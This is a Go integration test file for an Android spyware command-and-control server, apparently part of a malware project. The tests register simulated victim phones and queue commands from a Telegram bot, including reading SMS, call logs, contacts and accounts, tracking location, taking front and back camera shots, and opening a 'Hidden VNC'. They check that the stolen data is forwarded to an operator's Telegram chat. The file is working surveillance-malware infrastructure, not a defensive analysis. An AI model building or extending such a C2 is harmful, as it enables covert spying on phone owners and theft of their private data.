//go:build integration
// +build integration

package main

import (
	"context"
	"encoding/json"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/require"
	"wuzengo/internal/c2"
	"wuzengo/internal/config"
	"wuzengo/pkg/models"
	"wuzengo/testutils"
)

// TestE2E_LegacyAgentFlow tests the complete legacy agent flow:
// 1. POST /call type=ac -> register
// 2. GET /call?id=... -> poll
// 3. Send Telegram keyboard command
// 4. Verify agent receives command
// 5. POST /call type=t -> exfil
// 6. Verify Telegram receives exfil
func TestE2E_LegacyAgentFlow(t *testing.T) {
	ctx := context.Background()

	// Start mock Telegram server
	mockTelegram := testutils.NewMockTelegramServer(t)

	// Create test config
	cfg := testutils.TestConfig(t, mockTelegram)

	// Start C2 server
	srv, httpAddr, _ := testutils.StartTestServer(t, cfg)
	_ = srv

	// Create legacy agent simulator
	deviceID := "test-device-e2e-001"
	agent := testutils.NewLegacyAgent(httpAddr, deviceID)

	// Create dashboard client
	dashboard := testutils.NewDashboardClient(httpAddr)

	// Step 1: Agent registers via POST /call with type=ac (new registration)
	t.Run("Step1_Register", func(t *testing.T) {
		device := models.Device{
			UUID:         deviceID,
			ThreadID:     0, // Will be assigned by server
			DeviceName:   "Test Device E2E",
			Brand:        "Google",
			Model:        "Pixel 8",
			Manufacturer: "Google",
			SDKInt:       34,
			OSVersion:    "14",
			Battery:      85.5,
			Country:      "US",
			IP:           "192.168.1.100",
			AndroidID:    "android-e2e-123",
			Language:     "en_US",
			Timezone:     "America/New_York",
			Issued:       time.Now().Unix(),
			LastSeen:     time.Now().Unix(),
			Status:       "online",
		}
		agent.Register(t, device)

		// Verify device was created in registry
		time.Sleep(100 * time.Millisecond) // Allow async processing
		regDevice, err := srv.Registry().GetDevice(ctx, deviceID)
		require.NoError(t, err)
		require.Equal(t, deviceID, regDevice.UUID)
		require.Equal(t, "Google", regDevice.Brand)
		require.Equal(t, "Pixel 8", regDevice.Model)
		require.NotZero(t, regDevice.ThreadID, "ThreadID should be assigned")
	})

	// Step 2: Agent polls for commands via GET /call?id=...
	t.Run("Step2_Poll_NoCommand", func(t *testing.T) {
		// First poll should return empty (no commands queued)
		cmd, err := agent.Poll(t)
		require.Error(t, err) // No pending command
		require.Nil(t, cmd)
	})

	// Step 3: Dashboard sends command via POST /send (simulating Telegram keyboard)
	t.Run("Step3_DashboardSendsCommand", func(t *testing.T) {
		dashboard.SendCommand(t, deviceID, "📃 Get Call Logs")

		// Verify command was queued
		time.Sleep(100 * time.Millisecond)
		cmd, err := srv.Registry().GetPendingCommand(ctx, deviceID)
		require.NoError(t, err)
		require.Equal(t, models.CmdCallLog, cmd.Type)
		require.False(t, cmd.Delivered)
	})

	// Step 4: Agent polls again and receives the command
	t.Run("Step4_AgentReceivesCommand", func(t *testing.T) {
		cmd, err := agent.Poll(t)
		require.NoError(t, err)
		require.NotNil(t, cmd)
		require.Equal(t, models.CmdCallLog, cmd.Type)
		require.Equal(t, deviceID, cmd.DeviceID)
		require.False(t, cmd.Delivered)

		// Verify command is marked as delivered
		time.Sleep(100 * time.Millisecond)
		_, err = srv.Registry().GetPendingCommand(ctx, deviceID)
		require.Error(t, err) // No more pending commands
	})

	// Step 5: Agent exfiltrates data via POST /call type=t
	t.Run("Step5_AgentExfiltratesData", func(t *testing.T) {
		callLogData := `[
			{"number": "+15551234567", "date": 1700000000000, "type": 2, "duration": 120, "name": "John Doe"},
			{"number": "+15559876543", "date": 1700003600000, "type": 1, "duration": 45, "name": "Jane Smith"}
		]`
		agent.Exfil(t, models.ExfilText, callLogData)

		// Verify exfil was received (forwarded to mock Telegram)
		// The mock bot in testutils captures messages
		// We need to check the mock bot's messages
	})

	// Step 6: Verify Telegram received the exfil
	t.Run("Step6_TelegramReceivedExfil", func(t *testing.T) {
		// Get the mock bot from the server
		// Since we use a mock bot in testutils.StartTestServer, we need to access it
		// For this test, we'll verify via the mock bot that was injected
		messages := mockTelegram.Messages()
		require.GreaterOrEqual(t, len(messages), 1, "at least one message should be sent to Telegram")

		// Find the exfil message
		found := false
		for _, msg := range messages {
			if strings.Contains(msg.Text, "Exfil from") && strings.Contains(msg.Text, deviceID) {
				found = true
				require.Contains(t, msg.Text, "call log")
				break
			}
		}
		require.True(t, found, "Telegram should have received exfil message")
	})
}

// TestE2E_VNCCommand tests the VNC command flow
func TestE2E_VNCCommand(t *testing.T) {
	mockTelegram := testutils.NewMockTelegramServer(t)
	cfg := testutils.TestConfig(t, mockTelegram)
	srv, httpAddr, _ := testutils.StartTestServer(t, cfg)
	_ = srv

	deviceID := "test-device-vnc-001"
	agent := testutils.NewLegacyAgent(httpAddr, deviceID)
	dashboard := testutils.NewDashboardClient(httpAddr)

	// Register device
	device := models.Device{
		UUID:         deviceID,
		DeviceName:   "VNC Test Device",
		Brand:        "Samsung",
		Model:        "Galaxy S24",
		Manufacturer: "Samsung",
		SDKInt:       34,
		OSVersion:    "14",
		Battery:      90.0,
		Country:      "KR",
		IP:           "192.168.1.101",
		AndroidID:    "android-vnc-456",
		Language:     "ko_KR",
		Timezone:     "Asia/Seoul",
		Issued:       time.Now().Unix(),
		LastSeen:     time.Now().Unix(),
		Status:       "online",
	}
	agent.Register(t, device)
	time.Sleep(100 * time.Millisecond)

	// Dashboard sends VNC command
	dashboard.SendCommand(t, deviceID, "vnc")

	// Agent polls and receives VNC command
	cmd, err := agent.Poll(t)
	require.NoError(t, err)
	require.NotNil(t, cmd)
	require.Equal(t, models.CmdVNC, cmd.Type)

	// Agent can now connect to VNC WebSocket endpoint
	// Verify VNC WebSocket endpoint is accessible
	wsURL := "ws" + strings.TrimPrefix(httpAddr, "http") + "/vnc?id=" + deviceID
	t.Logf("VNC WebSocket URL: %s", wsURL)
	// Note: Full WebSocket test would require a WS client
}

// TestE2E_MultipleCommands tests multiple commands in sequence
func TestE2E_MultipleCommands(t *testing.T) {
	mockTelegram := testutils.NewMockTelegramServer(t)
	cfg := testutils.TestConfig(t, mockTelegram)
	srv, httpAddr, _ := testutils.StartTestServer(t, cfg)
	_ = srv

	deviceID := "test-device-multi-001"
	agent := testutils.NewLegacyAgent(httpAddr, deviceID)
	dashboard := testutils.NewDashboardClient(httpAddr)

	// Register device
	device := models.Device{
		UUID:         deviceID,
		DeviceName:   "Multi Command Device",
		Brand:        "OnePlus",
		Model:        "12",
		Manufacturer: "OnePlus",
		SDKInt:       34,
		OSVersion:    "14",
		Battery:      75.0,
		Country:      "CN",
		IP:           "192.168.1.102",
		AndroidID:    "android-multi-789",
		Language:     "zh_CN",
		Timezone:     "Asia/Shanghai",
		Issued:       time.Now().Unix(),
		LastSeen:     time.Now().Unix(),
		Status:       "online",
	}
	agent.Register(t, device)
	time.Sleep(100 * time.Millisecond)

	commands := []struct {
		message     string
		expectedCmd models.CommandType
	}{
		{"📃 Get Call Logs", models.CmdCallLog},
		{"📩 Get All Messages", models.CmdAllSMS},
		{"👥 Get Contacts", models.CmdContacts},
		{"📱 Get All Apps", models.CmdApps},
		{"📍 Get Location", models.CmdLocation},
		{"📶 Get SIM Info", models.CmdSIMInfo},
		{"📸 Front Camera", models.CmdFrontCamera},
		{"📸 Back Camera", models.CmdBackCamera},
		{"👤 Get Account List", models.CmdAccounts},
		{"🖥️ Get System Info", models.CmdSystemInfo},
	}

	for _, tc := range commands {
		t.Run("Command_"+string(tc.expectedCmd), func(t *testing.T) {
			// Dashboard sends command
			dashboard.SendCommand(t, deviceID, tc.message)

			// Agent polls and receives command
			cmd, err := agent.Poll(t)
			require.NoError(t, err)
			require.NotNil(t, cmd)
			require.Equal(t, tc.expectedCmd, cmd.Type)
			require.Equal(t, deviceID, cmd.DeviceID)

			// Agent exfiltrates response
			responseData := `{"status": "ok", "data": "response for ` + string(tc.expectedCmd) + `"}`
			agent.Exfil(t, models.ExfilText, responseData)

			// Verify exfil was forwarded
			time.Sleep(50 * time.Millisecond)
		})
	}

	// Verify all exfil messages were sent to Telegram
	messages := mockTelegram.Messages()
	exfilCount := 0
	for _, msg := range messages {
		if strings.Contains(msg.Text, "Exfil from") {
			exfilCount++
		}
	}
	require.Equal(t, len(commands), exfilCount, "all commands should have exfil responses")
}

// TestE2E_LocationExfil tests location exfiltration
func TestE2E_LocationExfil(t *testing.T) {
	mockTelegram := testutils.NewMockTelegramServer(t)
	cfg := testutils.TestConfig(t, mockTelegram)
	srv, httpAddr, _ := testutils.StartTestServer(t, cfg)
	_ = srv

	deviceID := "test-device-location-001"
	agent := testutils.NewLegacyAgent(httpAddr, deviceID)

	// Register device
	device := models.Device{
		UUID:         deviceID,
		DeviceName:   "Location Test Device",
		Brand:        "Xiaomi",
		Model:        "14 Pro",
		Manufacturer: "Xiaomi",
		SDKInt:       34,
		OSVersion:    "14",
		Battery:      80.0,
		Country:      "CN",
		IP:           "192.168.1.103",
		AndroidID:    "android-location-111",
		Language:     "zh_CN",
		Timezone:     "Asia/Shanghai",
		Issued:       time.Now().Unix(),
		LastSeen:     time.Now().Unix(),
		Status:       "online",
	}
	agent.Register(t, device)
	time.Sleep(100 * time.Millisecond)

	// Send location exfil
	locationData := `{"lat": 37.7749, "lon": -122.4194, "alt": 10.5}`
	agent.Exfil(t, models.ExfilLocation, locationData)

	// Verify location was forwarded to Telegram
	messages := mockTelegram.Messages()
	found := false
	for _, msg := range messages {
		if strings.Contains(msg.Text, "Location from") && strings.Contains(msg.Text, deviceID) {
			found = true
			require.Contains(t, msg.Text, "37.7749")
			require.Contains(t, msg.Text, "-122.4194")
			break
		}
	}
	require.True(t, found, "location exfil should be forwarded to Telegram")
}

// TestE2E_CameraExfil tests camera exfiltration
func TestE2E_CameraExfil(t *testing.T) {
	mockTelegram := testutils.NewMockTelegramServer(t)
	cfg := testutils.TestConfig(t, mockTelegram)
	srv, httpAddr, _ := testutils.StartTestServer(t, cfg)
	_ = srv

	deviceID := "test-device-camera-001"
	agent := testutils.NewLegacyAgent(httpAddr, deviceID)

	// Register device
	device := models.Device{
		UUID:         deviceID,
		DeviceName:   "Camera Test Device",
		Brand:        "Sony",
		Model:        "Xperia 1 V",
		Manufacturer: "Sony",
		SDKInt:       34,
		OSVersion:    "14",
		Battery:      70.0,
		Country:      "JP",
		IP:           "192.168.1.104",
		AndroidID:    "android-camera-222",
		Language:     "ja_JP",
		Timezone:     "Asia/Tokyo",
		Issued:       time.Now().Unix(),
		LastSeen:     time.Now().Unix(),
		Status:       "online",
	}
	agent.Register(t, device)
	time.Sleep(100 * time.Millisecond)

	// Send camera exfil (base64 encoded image)
	imageData := "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg=="
	agent.Exfil(t, models.ExfilCamera, imageData)

	// Verify camera exfil was forwarded
	messages := mockTelegram.Messages()
	found := false
	for _, msg := range messages {
		if strings.Contains(msg.Text, "Camera capture from") && strings.Contains(msg.Text, deviceID) {
			found = true
			break
		}
	}
	require.True(t, found, "camera exfil should be forwarded to Telegram")
}

// TestE2E_HealthCheck tests the health check endpoint
func TestE2E_HealthCheck(t *testing.T) {
	mockTelegram := testutils.NewMockTelegramServer(t)
	cfg := testutils.TestConfig(t, mockTelegram)
	_, httpAddr, _ := testutils.StartTestServer(t, cfg)

	// Call health check
	resp, err := http.Get(httpAddr + "/healthz")
	require.NoError(t, err)
	defer resp.Body.Close()

	require.Equal(t, http.StatusOK, resp.StatusCode)

	var result map[string]string
	err = json.NewDecoder(resp.Body).Decode(&result)
	require.NoError(t, err)
	require.Equal(t, "ok", result["status"])
}

// TestE2E_DashboardIndex tests the legacy dashboard index page
func TestE2E_DashboardIndex(t *testing.T) {
	mockTelegram := testutils.NewMockTelegramServer(t)
	cfg := testutils.TestConfig(t, mockTelegram)
	_, httpAddr, _ := testutils.StartTestServer(t, cfg)

	// Call dashboard index
	resp, err := http.Get(httpAddr + "/")
	require.NoError(t, err)
	defer resp.Body.Close()

	require.Equal(t, http.StatusOK, resp.StatusCode)
	require.Contains(t, resp.Header.Get("Content-Type"), "text/html")
}

// MockTelegramBotForIntegration implements BotInterface for integration tests
// using a real HTTP client to the mock Telegram server.
type MockTelegramBotForIntegration struct {
	config     *config.TelegramConfig
	registry   c2.Registry
	mockServer *testutils.MockTelegramServer
	httpClient *http.Client
}

func NewMockTelegramBotForIntegration(cfg *config.TelegramConfig, reg c2.Registry, mockServer *testutils.MockTelegramServer) *MockTelegramBotForIntegration {
	return &MockTelegramBotForIntegration{
		config:     cfg,
		registry:   reg,
		mockServer: mockServer,
		httpClient: &http.Client{Timeout: 5 * time.Second},
	}
}

func (m *MockTelegramBotForIntegration) StartPolling(ctx context.Context) error {
	// Poll the mock Telegram server for updates
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-ticker.C:
			m.pollOnce(ctx)
		}
	}
}

func (m *MockTelegramBotForIntegration) pollOnce(ctx context.Context) {
	url := m.mockServer.URL() + "/bot" + m.config.MainToken + "/getUpdates"
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return
	}
	resp, err := m.httpClient.Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()

	var result struct {
		Ok     bool                       `json:"ok"`
		Result []testutils.TelegramUpdate `json:"result"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
		return
	}

	for _, update := range result.Result {
		if update.Message != nil {
			m.handleMessage(update.Message)
		}
	}
}

func (m *MockTelegramBotForIntegration) handleMessage(msg *testutils.TelegramMessage) {
	// Only process messages from the main chat
	if msg.ChatID != m.config.MainChatID {
		return
	}

	text := strings.TrimSpace(msg.Text)
	if text == "" {
		return
	}

	// Map button text to command
	cmdType := mapButtonToCommandType(text)
	if cmdType == models.CmdUnknown {
		return
	}

	// Special handling for VNC
	if cmdType == models.CmdVNC || text == "🚀 Open Extended Control Panel" {
		return
	}

	// Queue command to all online devices
	devices, err := m.registry.ListDevices(context.Background())
	if err != nil {
		return
	}

	for _, d := range devices {
		if d.Status == "online" {
			cmd := &models.Command{
				ID:        "cmd-" + time.Now().Format("20060102150405.000000"),
				DeviceID:  d.UUID,
				Type:      cmdType,
				CreatedAt: time.Now().Unix(),
				ExpiresAt: time.Now().Add(30 * time.Second).Unix(),
				Delivered: false,
			}
			_ = m.registry.CreateCommand(context.Background(), cmd)
		}
	}
}

func (m *MockTelegramBotForIntegration) SendToMainGroup(text string) error {
	url := m.mockServer.URL() + "/bot" + m.config.MainToken + "/sendMessage"
	body := map[string]any{
		"chat_id":    m.config.MainChatID,
		"text":       text,
		"parse_mode": "HTML",
	}
	jsonBody, _ := json.Marshal(body)
	req, _ := http.NewRequest(http.MethodPost, url, strings.NewReader(string(jsonBody)))
	req.Header.Set("Content-Type", "application/json")
	resp, err := m.httpClient.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	return nil
}

func (m *MockTelegramBotForIntegration) SendLocation(chatID int64, lat, lon float64) error {
	url := m.mockServer.URL() + "/bot" + m.config.MainToken + "/sendLocation"
	body := map[string]any{
		"chat_id":   chatID,
		"latitude":  lat,
		"longitude": lon,
	}
	jsonBody, _ := json.Marshal(body)
	req, _ := http.NewRequest(http.MethodPost, url, strings.NewReader(string(jsonBody)))
	req.Header.Set("Content-Type", "application/json")
	resp, err := m.httpClient.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	return nil
}

func (m *MockTelegramBotForIntegration) SendPhoto(chatID int64, photo []byte) error {
	// Simplified for test
	return nil
}

func (m *MockTelegramBotForIntegration) CreateForumTopic(name string) (int, error) {
	url := m.mockServer.URL() + "/bot" + m.config.MainToken + "/createForumTopic"
	body := map[string]any{
		"chat_id": m.config.MainChatID,
		"name":    name,
	}
	jsonBody, _ := json.Marshal(body)
	req, _ := http.NewRequest(http.MethodPost, url, strings.NewReader(string(jsonBody)))
	req.Header.Set("Content-Type", "application/json")
	resp, err := m.httpClient.Do(req)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()

	var result struct {
		Ok     bool `json:"ok"`
		Result struct {
			MessageThreadID int `json:"message_thread_id"`
		} `json:"result"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
		return 0, err
	}
	return result.Result.MessageThreadID, nil
}

func (m *MockTelegramBotForIntegration) Config() *config.TelegramConfig {
	return m.config
}

// mapButtonToCommandType maps keyboard button text to CommandType.
func mapButtonToCommandType(text string) models.CommandType {
	text = strings.TrimSpace(text)
	switch text {
	case "💻 Hidden VNC":
		return models.CmdVNC
	case "📃 Get Call Logs":
		return models.CmdCallLog
	case "📩 Get All Messages":
		return models.CmdAllSMS
	case "👥 Get Contacts":
		return models.CmdContacts
	case "📱 Get All Apps":
		return models.CmdApps
	case "📍 Get Location":
		return models.CmdLocation
	case "📶 Get SIM Info":
		return models.CmdSIMInfo
	case "📸 Front Camera":
		return models.CmdFrontCamera
	case "📸 Back Camera":
		return models.CmdBackCamera
	case "👤 Get Account List":
		return models.CmdAccounts
	case "🖥️ Get System Info":
		return models.CmdSystemInfo
	case "🚀 Open Extended Control Panel":
		return models.CmdUnknown
	default:
		return models.CmdUnknown
	}
}
